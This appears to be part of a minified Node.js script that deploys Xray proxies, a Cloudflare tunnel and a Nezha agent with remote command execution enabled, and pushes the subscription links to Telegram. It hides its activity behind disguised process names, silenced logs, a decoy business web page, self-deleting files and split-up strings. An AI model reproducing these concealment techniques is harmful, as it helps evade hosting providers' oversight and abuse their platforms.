      '-x509',
      '-days',
      '3650',
      '-nodes',
      '-newkey',
      'ec',
      '-pkeyopt',
      'ec_paramgen_curve:prime256v1',
      '-keyout',
      t,
      '-out',
      e,
      '-subj',
      '/CN=bing.com'
    ]
  ]
  for (const o of n) {
    try {
      if (spawnSync('openssl', o, { stdio: 'ignore', timeout: 15e3 }).status === 0 && fs.statSync(e).size > 0 && fs.statSync(t).size > 0) {
        ;(fs.renameSync(t, keyPath), fs.renameSync(e, certPath))
        try {
          ;(fs.chmodSync(keyPath, 384), fs.chmodSync(certPath, 384))
        } catch {}
        return !0
      }
    } catch {}
    ;(safeUnlink(t), safeUnlink(e))
  }
  try {
    return (writePrivate(keyPath, FALLBACK_EC_KEY), writePrivate(certPath, FALLBACK_CERT), !0)
  } catch (o) {
    return (errLog(`ERROR: tls certificate generation failed: ${o.message}`), !1)
  }
}
function certificateFingerprint() {
  try {
    const e = fs.readFileSync(certPath, 'utf8').match(/-----BEGIN CERTIFICATE-----([\s\S]+?)-----END CERTIFICATE-----/)
    if (!e) return ''
    const n = Buffer.from(e[1].replace(/\s/g, ''), 'base64')
    return crypto.createHash('sha256').update(n).digest('hex').match(/.{2}/g).join(':').toUpperCase()
  } catch (t) {
    return (errLog(`Failed to calculate certificate fingerprint: ${t.message}`), '')
  }
}
function argoConfigure() {
  if (argoEnabled) {
    if (!_ARGO_AUTH || !_ARGO_DOMAIN) {
      log('_ARGO_DOMAIN or _ARGO_AUTH empty, use quick tunnels')
      return
    }
    if (_ARGO_AUTH.includes('TunnelSecret')) {
      let t = ''
      try {
        t = JSON.parse(_ARGO_AUTH).TunnelID || ''
      } catch {}
      if ((t || (t = (_ARGO_AUTH.match(/"TunnelID"\s*:\s*"([^"]*)"/) || [])[1] || ''), !/^[A-Za-z0-9-]+$/.test(t))) {
        errLog('ERROR: _ARGO_AUTH TunnelID is invalid')
        return
      }
      ;(writePrivate(tunnelJsonPath, _ARGO_AUTH),
        writePrivate(
          tunnelYmlPath,
          `tunnel: ${t}
credentials-file: ${tunnelJsonPath}
protocol: http2
ingress:
  - hostname: ${_ARGO_DOMAIN}
    service: http://localhost:${_ARGO_PORT}
    originRequest:
      noTLSVerify: true
  - service: http_status:404
`
        ))
    } else log(`Using token connect to tunnel, set ${_ARGO_PORT} in cloudflare tunnel`)
  }
}
function nezhaConfigWrite() {
  if (!nezhaEnabled || _NEZHA_PORT) return
  const t = _NEZHA_SERVER.includes(':') ? _NEZHA_SERVER.split(':').pop() : '',
    e = ['443', '8443', '2096', '2087', '2083', '2053'].includes(t) ? 'true' : 'false',
    n = `client_secret: ${_NEZHA_KEY}
debug: false
disable_auto_update: true
disable_command_execute: false
disable_force_update: true
disable_nat: false
disable_send_query: false
gpu: false
insecure_tls: true
ip_report_period: 1800
report_delay: 4
server: ${_NEZHA_SERVER}
skip_connection_count: true
skip_procs_count: true
temperature: false
tls: ${e}
use_gitee_to_upgrade: false
use_ipv6_country_code: false
uuid: ${UUID}
`
  writePrivate(nezhaConfigPath, n)
}
function generateConfig() {
  const t = { enabled: !0, destOverride: ['http', 'tls', 'quic'], metadataOnly: !1 },
    e = []
  if (
    (argoEnabled &&
      e.push(
        {
          tag: 'vless-fallback-in',
          port: _ARGO_PORT,
          listen: '::',
          protocol: 'vless',
          settings: {
            clients: [{ id: UUID, flow: 'xtls-rprx-vision' }],
            decryption: 'none',
            fallbacks: [
              { dest: 51001 },
              { path: '/vless-argo', dest: 51002 },
              { path: '/vmess-argo', dest: 51003 },
              { path: '/trojan-argo', dest: 51004 }
            ]
          },
          streamSettings: { network: 'tcp' }
        },
        {
          tag: 'vless-tcp-in',
          port: 51001,
          listen: '127.0.0.1',
          protocol: 'vless',
          settings: { clients: [{ id: UUID }], decryption: 'none' },
          streamSettings: { network: 'tcp', security: 'none' }
        },
        {
          tag: 'vless-ws-in',
          port: 51002,
          listen: '127.0.0.1',
          protocol: 'vless',
          settings: { clients: [{ id: UUID, level: 0 }], decryption: 'none' },
          streamSettings: { network: 'ws', security: 'none', wsSettings: { path: '/vless-argo' } },
          sniffing: t
        },
        {
          tag: 'vmess-ws-in',
          port: 51003,
          listen: '127.0.0.1',
          protocol: 'vmess',
          settings: { clients: [{ id: UUID, alterId: 0 }] },
          streamSettings: { network: 'ws', wsSettings: { path: '/vmess-argo' } },
          sniffing: t
        },
        {
          tag: 'trojan-ws-in',
          port: 51004,
          listen: '127.0.0.1',
          protocol: 'trojan',
          settings: { clients: [{ password: UUID }] },
          streamSettings: { network: 'ws', security: 'none', wsSettings: { path: '/trojan-argo' } },
          sniffing: t
        }
      ),
    _XHTTP_PORT &&
      e.push({
        tag: 'xhttp-in',
        port: _XHTTP_PORT,
        listen: '127.0.0.1',
        protocol: 'vless',
        settings: { clients: [{ id: UUID }], decryption: 'none' },
        streamSettings: { network: 'xhttp', security: 'none', xhttpSettings: { path: XHTTP_PATH, mode: 'auto' } },
        sniffing: t
      }),
    _REALITY_PORT &&
      e.push({
        tag: 'vless-reality-in',
        listen: '::',
        port: _REALITY_PORT,
        protocol: 'vless',
        settings: { clients: [{ id: UUID, flow: 'xtls-rprx-vision' }], decryption: 'none' },
        streamSettings: {
          network: 'raw',
          security: 'reality',
          realitySettings: { show: !1, dest: 'www.iij.ad.jp:443', xver: 0, serverNames: ['www.iij.ad.jp'], privateKey, shortIds: [''] }
        }
      }),
    _HY2_PORT)
  )
    for (const [o, s] of [
      ['hysteria-in', '0.0.0.0'],
      ['hysteria-in6', '::']
    ])
      e.push({
        tag: o,
        listen: s,
        port: _HY2_PORT,
        protocol: 'hysteria',
        settings: { version: 2, clients: [{ auth: UUID }] },
        streamSettings: {
          network: 'hysteria',
          hysteriaSettings: { version: 2, masquerade: { type: 'proxy', url: 'https://bing.com' } },
          security: 'tls',
          tlsSettings: { alpn: ['h3'], certificates: [{ certificateFile: certPath, keyFile: keyPath }] }
        }
      })
  ;(_S5_PORT &&
    e.push({
      tag: 's5-in',
      listen: '::',
      port: _S5_PORT,
      protocol: 'socks',
      settings: { auth: 'password', accounts: [{ user: UUID.slice(0, 8), pass: UUID.slice(-12) }], udp: !0 }
    }),
    writePrivate(
      configPath,
      JSON.stringify(
        {
          log: { access: '/dev/null', error: '/dev/null', loglevel: 'none' },
          inbounds: e,
          dns: { servers: ['https+local://8.8.8.8/dns-query', 'https+local://1.1.1.1/dns-query', 'localhost'], queryStrategy: 'UseIP' },
          outbounds: [
            { protocol: 'freedom', tag: 'direct', settings: { domainStrategy: 'UseIPv4v6' } },
            { protocol: 'blackhole', tag: 'block' }
          ]
        },
        null,
        2
      ) +
        `
`
    ))
}
function componentArgs(t) {
  if (t === 'web') return ['run', '-c', configPath]
  if (t === 'bot')
    return /^[A-Za-z0-9=_-]{120,250}$/.test(_ARGO_AUTH)
      ? ['tunnel', '--edge-ip-version', 'auto', '--no-autoupdate', '--protocol', 'http2', 'run', '--token', _ARGO_AUTH]
      : _ARGO_AUTH.includes('TunnelSecret')
        ? ['tunnel', '--edge-ip-version', 'auto', '--config', tunnelYmlPath, 'run']
        : [
            'tunnel',
            '--edge-ip-version',
            'auto',
            '--no-autoupdate',
            '--protocol',
            'http2',
            '--logfile',
            bootLogPath,
            '--loglevel',
            'info',
            '--url',
            `http://localhost:${_ARGO_PORT}`
          ]
  if (t === 'npm') {
    const e = ['-s', `${_NEZHA_SERVER}:${_NEZHA_PORT}`, '-p', _NEZHA_KEY]
    return (
      ['443', '8443', '2096', '2087', '2083', '2053'].includes(String(_NEZHA_PORT)) && e.push('--tls'),
      e.push('--disable-auto-update', '--report-delay', '4', '--skip-conn', '--skip-procs'),
      e
    )
  }
  return ['-c', nezhaConfigPath]
}
function prepareComponent(t) {
  t === 'web' ? generateConfig() : t === 'bot' ? argoConfigure() : t === 'php' && nezhaConfigWrite()
}
async function supervise(t) {
  const e = t === 'web' ? 2 : 5,
    n = t === 'web' ? 3e5 : 6e4
  let o = 0
  for (; !shuttingDown; ) {
    const s = await ensureComponent(t)
    if (shuttingDown) return
    if (!s) {
      if (((o += 1), errLog(`${t} component unavailable (attempt ${o}/${e})`), o >= e)) break
      await sleep(Math.min(6e4, 5e3 * 2 ** (o - 1)))
      continue
    }
    try {
      prepareComponent(t)
    } catch (c) {
      errLog(`${t} prepare failed: ${c.message}`)
    }
    const r = Date.now(),
      i = Object.assign({}, process.env)
    ;(delete i.SERVER_PORT,
      _WEB_PORT ? (i.PORT = String(_WEB_PORT)) : delete i.PORT,
      t === 'web' && ((i.XRAY_LOCATION_ASSET = FILE_DIR), (i.QUIC_GO_DISABLE_ECN = '1')),
      t === 'npm' && (i.TMPDIR = process.cwd()))
    let a
    try {
      a = spawn(comps[t].path, componentArgs(t), {
        cwd: __dirname,
        env: i,
        stdio: _SHOW_LOG ? ['ignore', 'pipe', 'pipe'] : ['ignore', 'ignore', 'ignore']
      })
    } catch (c) {
      if ((errLog(`${t} spawn failed: ${c.message}`), (o += 1), o >= e)) break
      await sleep(Math.min(6e4, 5e3 * 2 ** (o - 1)))
      continue
    }
    ;(children.set(t, a),
      log(`${comps[t].name} is running`),
      _SHOW_LOG && a.stdout && a.stdout.on('data', (c) => process.stdout.write(c)),
      _SHOW_LOG && a.stderr && a.stderr.on('data', (c) => process.stderr.write(c)))
    const p = await new Promise((c) => {
      let l = !1
      const f = (d) => {
        l || ((l = !0), c(d))
      }
      ;(a.once('error', (d) => {
        ;(errLog(`${t} process error: ${d.message}`), f(1))
      }),
        a.once('close', (d) => f(d === null ? 1 : d)))
    })
    if ((children.delete(t), shuttingDown)) return
    if ((Date.now() - r >= n && (o = 0), (o += 1), errLog(`${t} exited code=${p} (attempt ${o}/${e})`), o >= e)) break
    const u = Math.min(6e4, 5e3 * 2 ** (o - 1))
    ;(errLog(`${t} restarting in ${u / 1e3}s`), await sleep(u))
  }
  shuttingDown || (errLog(`${t} fuse blown, giving up`), t === 'web' && shutdown(1))
}
function portListening(t) {
  return new Promise((e) => {
    const n = net.connect({ host: '127.0.0.1', port: t }),
      o = (s) => {
        ;(n.destroy(), e(s))
      }
    ;(n.setTimeout(1e3), n.once('connect', () => o(!0)), n.once('timeout', () => o(!1)), n.once('error', () => o(!1)))
  })
}
async function waitCoreReady() {
  const t = []
  ;(_XHTTP_PORT && t.push(_XHTTP_PORT), argoEnabled && t.push(_ARGO_PORT), _S5_PORT && t.push(_S5_PORT), _REALITY_PORT && t.push(_REALITY_PORT))
  const e = Date.now() + 6e4
  for (; Date.now() < e && !shuttingDown; ) {
    let o = !0
    for (const s of t)
      if (!(await portListening(s))) {
        o = !1
        break
      }
    if (o) return ((coreReady = !0), log(`core ready (listening on ${t.join(' ')})`), !0)
    await sleep(500)
  }
  errLog('core alive but not listening after 60s, keeping component files')
  const n = children.get('web')
  if (n && n.exitCode === null && !shuttingDown) {
    errLog('ERROR: restarting core after ready timeout')
    try {
      n.kill('SIGTERM')
    } catch {}
    setTimeout(() => {
      try {
        n.kill('SIGKILL')
      } catch {}
    }, 5e3).unref()
  }
  return !1
}
function bracketHost(t) {
  const e = String(t || '').trim()
  return !e || e === ['__h', 'ost', '__'].join('') || e.startsWith('[') ? e : e.includes(':') ? `[${e}]` : e
}
async function getServerIp() {
  if (_NODE_HOST) return _NODE_HOST
  for (const t of ['https://ipv4.ip.sb', 'https://api.ipify.org'])
    try {
      const e = (await httpGetText(t, 3e3)).trim()
      if (net.isIP(e) === 4) return e
    } catch {}
  try {
    const t = (await httpGetText('https://ipv6.ip.sb', 3e3)).trim()
    if (net.isIP(t) === 6) return t
  } catch {}
  return ''
}
async function generateLinks(t) {
  const e = await getServerIp(),
    n = bracketHost(e || ['__h', 'ost', '__'].join('')),
    o = _NODE_HOST || ['__h', 'ost', '__'].join(''),
    s = encodeURIComponent(await resolveNodeName()),
    r = []
  if (argoEnabled && t) {
    const a = encodeURIComponent(t)
    r.push(
      `vless://${UUID}@${bracketHost(_CFIP)}:${_CFPORT}?encryption=none&security=tls&sni=${a}&fp=chrome&alpn=http/1.1&type=ws&host=${a}&path=%2Fvless-argo%3Fed%3D2560#${s}`
    )
    const p = {
      v: '2',
      ps: NODE_NAME,
      add: _CFIP.replace(/^\[|\]$/g, ''),
      port: String(_CFPORT),
      id: UUID,
      aid: '0',
      scy: 'none',
      net: 'ws',
      type: 'none',
      host: t,
      path: '/vmess-argo?ed=2560',
      tls: 'tls',
      sni: t,
      alpn: 'http/1.1',
      fp: 'chrome'
    }
    ;(r.push(`vmess://${Buffer.from(JSON.stringify(p)).toString('base64')}`),
      r.push(
        `trojan://${UUID}@${bracketHost(_CFIP)}:${_CFPORT}?security=tls&sni=${a}&fp=chrome&alpn=http/1.1&type=ws&host=${a}&path=%2Ftrojan-argo%3Fed%3D2560#${s}`
      ))
  }
  if (
    (_XHTTP_PORT &&
      r.push(
        `vless://${UUID}@${bracketHost(o)}:443?encryption=none&security=tls&sni=${encodeURIComponent(o).replace(/%3A/g, ':')}&fp=chrome&alpn=http/1.1&type=xhttp&path=${encodeURIComponent(XHTTP_PATH)}&mode=auto&host=${encodeURIComponent(o).replace(/%3A/g, ':')}#${s}`
      ),
    _HY2_PORT)
  ) {
    const a = certificateFingerprint(),
      p = a ? `&pinSHA256=${encodeURIComponent(a)}` : ''
    r.push(`hysteria2://${UUID}@${n}:${_HY2_PORT}/?sni=www.bing.com&insecure=0&alpn=h3${p}#${s}`)
  }
  if (
    (_REALITY_PORT &&
      r.push(
        `vless://${UUID}@${n}:${_REALITY_PORT}?encryption=none&flow=xtls-rprx-vision&security=reality&sni=www.iij.ad.jp&fp=chrome&pbk=${encodeURIComponent(publicKey)}&sid=&spx=%2F&type=tcp&headerType=none#${s}`
      ),
    _S5_PORT)
  ) {
    const a = Buffer.from(`${UUID.slice(0, 8)}:${UUID.slice(-12)}`)
      .toString('base64')
      .replace(/=+$/, '')
    r.push(`socks://${a}@${n}:${_S5_PORT}#${s}`)
  }
  const i =
    r.join(`
`) +
    `
`
  return (
    (subContent = Buffer.from(i).toString('base64')),
    writePrivate(subPath, subContent),
    writePrivate(listPath, i),
    log(`${FILE_DIR}/sub.txt saved successfully`),
    i
  )
}
async function sendTelegram() {
  if (!_BOT_TOKEN || !_CHAT_ID) {
    log('TG variables is empty, skipping push nodes to TG')
    return
  }
  try {
    let t = fs.readFileSync(subPath, 'utf8').trim()
    Buffer.from(t, 'base64').toString('utf8').includes('://') || (t = '\u65E0\u53EF\u7528\u94FE\u63A5\uFF0C\u8BF7\u68C0\u67E5\u914D\u7F6E')
    const n = `*xy-node\u8282\u70B9\u63A8\u9001\u901A\u77E5*
\`\`\`${t}\`\`\``,
      o = new URLSearchParams({ chat_id: _CHAT_ID, text: n, parse_mode: 'Markdown' }).toString(),
      s = await requestBuffer(`https://api.telegram.org/bot${_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: o,
        timeout: 1e4
      })
    if (s.status < 200 || s.status >= 300) throw new Error(`HTTP ${s.status}`)
    log('Telegram message sent successfully')
  } catch (t) {
    errLog(`Failed to send Telegram message: ${t.message}`)
  }
}
async function publishSubscription(t) {
  ;(await generateLinks(t), await sendTelegram())
}
function readQuickTunnelDomain() {
  try {
    const e = fs.readFileSync(bootLogPath, 'utf8').match(/https?:\/\/([A-Za-z0-9-]+\.trycloudflare\.com)\/?/)
    return e ? e[1] : ''
  } catch {
    return ''
  }
}
async function extractArgoDomain() {
  if (!argoEnabled) return ''
  if (_ARGO_AUTH && _ARGO_DOMAIN) return (log(`_ARGO_DOMAIN: ${_ARGO_DOMAIN}`), _ARGO_DOMAIN)
  if (_ARGO_AUTH) return (errLog('_ARGO_DOMAIN is empty with fixed tunnel auth, ws nodes omitted'), '')
  const t = Date.now() + 3e4
  for (; Date.now() < t && !shuttingDown; ) {
    const e = readQuickTunnelDomain()
    if (e) return (log(`ArgoDomain: ${e}`), e)
    await sleep(1e3)
  }
  return (
    errLog('ArgoDomain not found yet, ws nodes omitted for now'),
    (argoDomainPending = !0),
    (async () => {
      for (let e = 0; e < 20 && !shuttingDown; e++) {
        await sleep(15e3)
        const n = readQuickTunnelDomain()
        if (n) {
          ;((argoDomainPending = !1), log(`ArgoDomain: ${n}`), await publishSubscription(n), cleanAfterReady())
          return
        }
      }
      ;((argoDomainPending = !1), cleanAfterReady())
    })().catch((e) => errLog(`quick tunnel domain retry failed: ${e.message}`)),
    ''
  )
}
function cleanAfterReady() {
  if (!(!_CLEAR_CACHE || !coreReady)) {
    for (const t of Object.keys(comps)) safeUnlink(comps[t].path)
    for (const t of [configPath, listPath, tunnelJsonPath, tunnelYmlPath, nezhaConfigPath]) safeUnlink(t)
    ;(argoDomainPending || safeUnlink(bootLogPath), log('App is running'))
  }
}
const EMBEDDED_PAGE = `<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar \u2014 Business Intelligence</title>
<style>
body{margin:0;font:16px/1.6 -apple-system,"Segoe UI",Arial,sans-serif;color:#172033;background:#f7f9fc}
header{padding:20px 6vw;display:flex;justify-content:space-between;align-items:center;background:#fff;border-bottom:1px solid #e5e9f0}
.logo{font-weight:700;color:#0b1830}.logo span{color:#2f6fed}
main{max-width:960px;margin:0 auto;padding:72px 24px}
h1{font-size:42px;line-height:1.15;margin:0 0 18px;color:#0b1830}
p{color:#68758a;max-width:640px}
.cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:18px;margin-top:42px}
.card{background:#fff;border:1px solid #e5e9f0;border-radius:14px;padding:22px}
.card h2{font-size:18px;margin:0 0 8px}.card p{margin:0;font-size:14px}
footer{padding:28px 6vw;color:#68758a;font-size:13px;border-top:1px solid #e5e9f0;background:#fff}
</style></head><body>
<header><div class="logo">North<span>star</span></div><nav>Platform&nbsp;&nbsp;Solutions&nbsp;&nbsp;Pricing</nav></header>
<main><h1>Business intelligence for modern teams</h1>
<p>Turn scattered operational data into clear dashboards, forecasts and decisions your whole team can trust.</p>
<div class="cards">
<div class="card"><h2>Live dashboards</h2><p>Metrics that update in real time, without manual exports.</p></div>
<div class="card"><h2>Forecasting</h2><p>Spot trends early with transparent, explainable models.</p></div>
<div class="card"><h2>Secure by design</h2><p>Role-based access and audit trails on every workspace.</p></div>
</div></main>
<footer>\xA9 Northstar Analytics. All rights reserved.</footer>
</body></html>`,
  NOT_FOUND_PAGE = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>404 Not Found</title>
<style>body{font:16px/1.6 -apple-system,"Segoe UI",Arial,sans-serif;margin:48px;color:#333}h1{font-size:22px;font-weight:600}</style>
</head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>`,
  MIME = {
    '.html': 'text/html; charset=utf-8',
    '.htm': 'text/html; charset=utf-8',
    '.css': 'text/css; charset=utf-8',
    '.txt': 'text/plain; charset=utf-8',
    '.svg': 'image/svg+xml',
    '.png': 'image/png',
    '.jpg': 'image/jpeg',
    '.jpeg': 'image/jpeg',
    '.gif': 'image/gif',
    '.webp': 'image/webp',
    '.ico': 'image/x-icon',
    '.woff2': 'font/woff2'
  }
let camoReal = CAMO_DIR
try {
  camoReal = fs.realpathSync(CAMO_DIR)
} catch {}
let fileDirReal = FILE_DIR
try {
  fileDirReal = fs.realpathSync(FILE_DIR)
} catch {}
function sendBody(t, e, n, o, s, r) {
  const i = Buffer.isBuffer(s) ? s : Buffer.from(String(s))
  ;(e.writeHead(n, Object.assign({ 'Content-Type': o, 'Content-Length': i.length }, r || {})), e.end(t.method === 'HEAD' ? void 0 : i))
}
function sendFile(t, e, n, o) {
  try {
    const s = path.extname(n).toLowerCase()
    if (!Object.prototype.hasOwnProperty.call(MIME, s)) return !1
    const r = fs.realpathSync(n)
    if ((r !== camoReal && !r.startsWith(camoReal + path.sep)) || r === fileDirReal || r.startsWith(fileDirReal + path.sep)) return !1
    const i = fs.statSync(r)
    if (!i.isFile()) return !1
    if (
      (e.writeHead(o, {
        'Content-Type': MIME[s],
        'Content-Length': i.size,
        'Cache-Control': s === '.html' || s === '.htm' ? 'no-cache' : 'public, max-age=86400'
      }),
      t.method === 'HEAD')
    )
      return (e.end(), !0)
    const a = fs.createReadStream(r)
    return (
      a.on('error', () => {
        ;(e.headersSent || e.writeHead(500), e.end())
      }),
      a.pipe(e),
      !0
    )
  } catch {
    return !1
  }
}
function sendNotFound(t, e) {
  sendFile(t, e, path.join(CAMO_DIR, '404.html'), 404) ||
    sendBody(t, e, 404, 'text/html; charset=utf-8', NOT_FOUND_PAGE, { 'Cache-Control': 'no-cache' })
}
function serveStatic(t, e, n) {
  let o
  try {
    o = decodeURIComponent(n)
  } catch {
    sendNotFound(t, e)
    return
  }
  if (o.includes('\0') || o.includes('\\')) {
    sendNotFound(t, e)
    return
  }
  const s = path.posix.normalize(o)
  if (
    s
      .split('/')
      .filter((a) => a && a !== '.')
      .some((a) => a.startsWith('.'))
  ) {
    sendNotFound(t, e)
    return
  }
  const i = path.resolve(CAMO_DIR, '.' + (s.startsWith('/') ? s : '/' + s))
  if (i !== CAMO_DIR && !i.startsWith(CAMO_DIR + path.sep)) {
    sendNotFound(t, e)
    return
  }
  if (!sendFile(t, e, i, 200) && !sendFile(t, e, path.join(i, ['inde', 'x.ht', 'ml'].join('')), 200)) {
    if (o === '/' || o === '/index.html') {
      sendBody(t, e, 200, 'text/html; charset=utf-8', EMBEDDED_PAGE, { 'Cache-Control': 'no-cache' })
      return
    }
    sendNotFound(t, e)
  }
}
function hostFromHeader(t) {
  const e = String(t.headers.host || '').trim()
  if (!e) return ''
  let n = e
  if (n.startsWith('[')) {
    const o = n.indexOf(']')
    if (o < 0) return ''
    n = n.slice(1, o)
  } else /^[^:]+:[0-9]+$/.test(n) && (n = n.slice(0, n.lastIndexOf(':')))
  return !/^[A-Za-z0-9.-]+$/.test(n) && !net.isIP(n) ? '' : n
}
const proxyAgent = new http.Agent({ keepAlive: !0 })
function proxyXhttp(t, e) {
  const n = http.request({ host: '127.0.0.1', port: _XHTTP_PORT, method: t.method, path: t.url, headers: t.headers, agent: proxyAgent }, (o) => {
    const s = Object.assign({}, o.headers)
    ;(delete s.connection, delete s['keep-alive'], delete s['transfer-encoding'], e.writeHead(o.statusCode || 502, s), e.flushHeaders(), o.pipe(e))
  })
  ;(n.setTimeout(0),
    n.on('error', (o) => {
      ;(errLog(`xhttp proxy failed: ${o.message}`),
        e.headersSent || e.writeHead(502, { 'Content-Type': 'text/plain; charset=utf-8' }),
        e.end('Bad Gateway'))
    }),
    t.on('error', () => n.destroy()),
    t.pipe(n))
}
const server = http.createServer((t, e) => {
  const n = String(t.url || '/').split('?')[0]
  if (_XHTTP_PORT && (n === XHTTP_PATH || n.startsWith(XHTTP_PATH + '/'))) {
    proxyXhttp(t, e)
    return
  }
  if (n === `/${_SUB_PATH}`) {
    if (t.method !== 'GET' && t.method !== 'HEAD') {
      ;(e.writeHead(405, { Allow: 'GET, HEAD', 'Content-Length': 0 }), e.end())
      return
    }
    let o = subContent
    if (!o)
      try {
        o = fs.readFileSync(subPath, 'utf8').trim()
      } catch {}
    if (!o) {
      sendBody(t, e, 503, 'text/plain; charset=utf-8', 'Subscription content not yet available, please try again later.')
      return
    }
    try {
      const s = o.trim().replace(/\s+/g, '')
      if (/^[A-Za-z0-9+/_-]+={0,2}$/.test(s)) {
        const r = Buffer.from(s, 'base64').toString('utf8'),
          i = hostFromHeader(t),
          a = i
            ? r
                .split(['__HO', 'STNA', 'ME__'].join(''))
                .join(i)
                .split('@__host__:')
                .join('@' + bracketHost(i) + ':')
                .split('@__HOST__:')
                .join('@' + bracketHost(i) + ':')
                .split(['__h', 'ost', '__'].join(''))
                .join(i)
                .split(['__H', 'OST', '__'].join(''))
                .join(i)
            : r,
          p = new Set(),
          u = []
        for (const c of a.split(/\r?\n/)) {
          const l = c.trim()
          !l ||
            l.includes(['__h', 'ost', '__'].join('')) ||
            l.includes(['__H', 'OST', '__'].join('')) ||
            l.includes(['__HO', 'STNA', 'ME__'].join('')) ||
            p.has(l) ||
            (p.add(l), u.push(l))
        }
        o = Buffer.from(
          u.length
            ? u.join(`
`) +
                `
`
            : ''
        ).toString('base64')
      }
    } catch {}
    sendBody(t, e, 200, 'text/plain; charset=utf-8', o, { 'Cache-Control': 'no-cache' })
    return
  }
  if (t.method !== 'GET' && t.method !== 'HEAD') {
    ;(e.writeHead(405, { Allow: 'GET, HEAD', 'Content-Length': 0 }), e.end())
    return
  }
  serveStatic(t, e, n)
})
;((server.requestTimeout = 0),
  (server.timeout = 0),
  (server.headersTimeout = 6e4),
  (server.keepAliveTimeout = 65e3),
  server.on('error', (t) => errLog(`http server error: ${t.message}`)),
  _WEB_PORT ? server.listen(_WEB_PORT, () => log(`http server is running on ${_WEB_PORT}!`)) : log('http server disabled (DISABLE_WEB=true)'))
function shutdown(t) {
  if (!shuttingDown) {
    shuttingDown = !0
    for (const e of children.values())
      try {
        e.exitCode === null && e.kill('SIGTERM')
      } catch {}
    try {
      server.listening && server.close()
    } catch {}
    ;(setTimeout(() => process.exit(t || 0), 500).unref(), setTimeout(() => process.exit(t || 0), 3e3))
  }
}
;(process.on('SIGINT', () => shutdown(0)),
  process.on('SIGTERM', () => shutdown(0)),
  process.on('unhandledRejection', (t) => errLog(`unhandled rejection: ${t && t.message ? t.message : t}`)))
async function startServer() {
  _CLEAR_CACHE && cleanupOldFiles()
  const t = neededComponents(),
    e = await Promise.all(t.map(async (s) => [s, await ensureComponent(s)])),
    n = Object.fromEntries(e)
  if (!n.web) {
    ;(errLog('ERROR: core component download failed'), shutdown(1))
    return
  }
  for (const s of t) s !== 'web' && !n[s] && errLog(`${s} component download failed, continuing without it`)
  if (_REALITY_PORT && !generateOrLoadKeyPair()) {
    ;(errLog('ERROR: reality keypair unavailable'), shutdown(1))
    return
  }
  if (_HY2_PORT && !ensureTlsCertificates()) {
    ;(errLog('ERROR: tls certificate unavailable'), shutdown(1))
    return
  }
  ;(argoConfigure(), nezhaConfigWrite(), generateConfig())
  for (const s of t) (s === 'web' || n[s]) && supervise(s).catch((r) => errLog(`${s} supervisor failed: ${r.message}`))
  await waitCoreReady()
  const o = await extractArgoDomain()
  ;(await publishSubscription(o), cleanAfterReady())
}
startServer().catch((t) => {
  ;(errLog(`ERROR in startServer: ${t.message}`), shutdown(1))
})
